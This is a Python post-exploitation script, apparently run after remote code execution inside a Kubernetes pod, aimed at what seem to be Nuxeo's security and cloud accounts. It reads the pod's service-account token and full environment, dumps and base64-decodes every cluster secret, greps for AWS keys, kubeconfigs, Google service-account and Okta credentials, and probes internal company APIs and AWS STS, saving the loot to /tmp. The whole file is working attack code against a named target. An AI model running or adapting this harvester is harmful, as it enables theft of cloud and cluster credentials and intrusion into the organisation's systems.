#!/usr/bin/env python3
"""i1441: post-RCE probe for goal #1043 (security account / NxSec / Google SA route)."""
import base64, json, os, re, ssl, urllib.request, urllib.error, datetime, socket

OUT='/tmp/i1441'
os.makedirs(OUT, exist_ok=True)
SA='/var/run/secrets/kubernetes.io/serviceaccount'
NS=open(SA+'/namespace').read().strip() if os.path.exists(SA+'/namespace') else 'platform'
TOK=open(SA+'/token').read().strip() if os.path.exists(SA+'/token') else ''
CTX=ssl._create_unverified_context()

def put(name, data):
    if isinstance(data, str): data=data.encode('utf-8','replace')
    open(os.path.join(OUT,name),'wb').write(data)
    return len(data)

def get(path):
    req=urllib.request.Request('https://kubernetes.default.svc'+path,
        headers={'Authorization':'Bearer '+TOK,'Accept':'application/json'})
    try:
        with urllib.request.urlopen(req, timeout=30, context=CTX) as r:
            return r.read()
    except urllib.error.HTTPError as e:
        return e.read()
    except Exception as e:
        return json.dumps({'error':repr(e)}).encode()

meta=[]
meta.append('TIME=%s NS=%s HOST=%s' % (datetime.datetime.utcnow().isoformat(), NS,
    open('/proc/sys/kernel/hostname').read().strip() if os.path.exists('/proc/sys/kernel/hostname') else '?'))
for c in ['id','uname -a','cat /etc/hostname']:
    meta.append('$ '+c+'\n'+os.popen(c+' 2>&1').read()[:4000])
put('meta.txt','\n'.join(meta))

# Environment (fresh GITHUB_PASSWORD etc.)
env=open('/proc/self/environ','rb').read().replace(b'\x00',b'\n').decode('utf-8','replace')
put('env-full.txt', env)

# All secrets
raw=get('/api/v1/secrets?limit=1000')
put('all-secrets-raw.json', raw)
try:
    items=json.loads(raw).get('items',[])
except Exception:
    items=[]

pat=re.compile(r'820410587685|nuxeo-automation-role|bouzouf|internal/task/configuration|nxsec|offices\.nuxeo|security-us-east-1|eksCluster|kubeconfig|aws_access_key_id|aws_secret_access_key|aws_session_token|google-service-account|nuxeo-security|security-automation|okta|api\.offices', re.I)
index=[]; hits=[]; kubeconfigs=[]
for it in items:
    m=it.get('metadata',{}) or {}
    ns=m.get('namespace'); name=m.get('name',''); typ=it.get('type','')
    data=it.get('data',{}) or {}
    index.append({'namespace':ns,'name':name,'type':typ,'keys':list(data.keys())})
    dec={}
    for k,v in data.items():
        try:
            text=base64.b64decode(v).decode('utf-8','replace')
        except Exception as e:
            text='<decode error %r>'%e
        dec[k]=text
        if len(text)<200000 and (pat.search(name) or pat.search(k) or pat.search(text)):
            hits.append({'namespace':ns,'name':name,'key':k,'type':typ,'text':text})
        if ('kubeconfig' in k.lower() or 'kubeconfig' in name.lower() or
            'server: https://' in text[:4000] or 'apiVersion: v1' in text[:500] and 'clusters:' in text[:4000]):
            kubeconfigs.append({'namespace':ns,'name':name,'key':k,'text':text})
put('secret-index.json', json.dumps(index,indent=2,ensure_ascii=False))
put('security-hits.json', json.dumps(hits,indent=2,ensure_ascii=False))
put('kubeconfigs.json', json.dumps(kubeconfigs,indent=2,ensure_ascii=False))

# Compact summary
lines=[]
for h in hits:
    lines.append('### %s/%s KEY %s TYPE %s\n%s' % (h['namespace'],h['name'],h['key'],h['type'],h['text']))
put('security-hits.txt','\n'.join(lines))

# Network probes to NxSec / Google / AWS endpoints from the pod
net=[]
def probe(url, headers=None):
    try:
        req=urllib.request.Request(url, headers=headers or {})
        with urllib.request.urlopen(req, timeout=15, context=CTX) as r:
            body=r.read(4000)
            net.append({'url':url,'status':r.status,'headers':dict(r.headers),'body':body.decode('utf-8','replace')})
    except urllib.error.HTTPError as e:
        net.append({'url':url,'status':e.code,'headers':dict(e.headers),'body':e.read(4000).decode('utf-8','replace')})
    except Exception as e:
        net.append({'url':url,'error':repr(e)})

for u in ['https://api.offices.nuxeo.com/','https://api.offices.nuxeo.com/config',
          'https://api.offices.nuxeo.com/version','https://api.offices.nuxeo.com/api',
          'https://api.offices.nuxeo.com/.webda/config.json',
          'https://api.offices.nuxeo.com/auth/config',
          'https://api.offices.nuxeo.com/tasks','https://api.offices.nuxeo.com/health',
          'https://api.offices.nuxeo.com/nxsec/configuration',
          'https://sts.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15']:
    probe(u)
put('network-probes.json', json.dumps(net,indent=2,ensure_ascii=False))

# AWS credentials from env?
awsenv={k:v for k,v in os.environ.items() if k.startswith('AWS')}
put('aws-env.json', json.dumps(awsenv,indent=2))

print('i1441 probe done: %d secrets, %d hits, %d kubeconfigs' % (len(items),len(hits),len(kubeconfigs)))
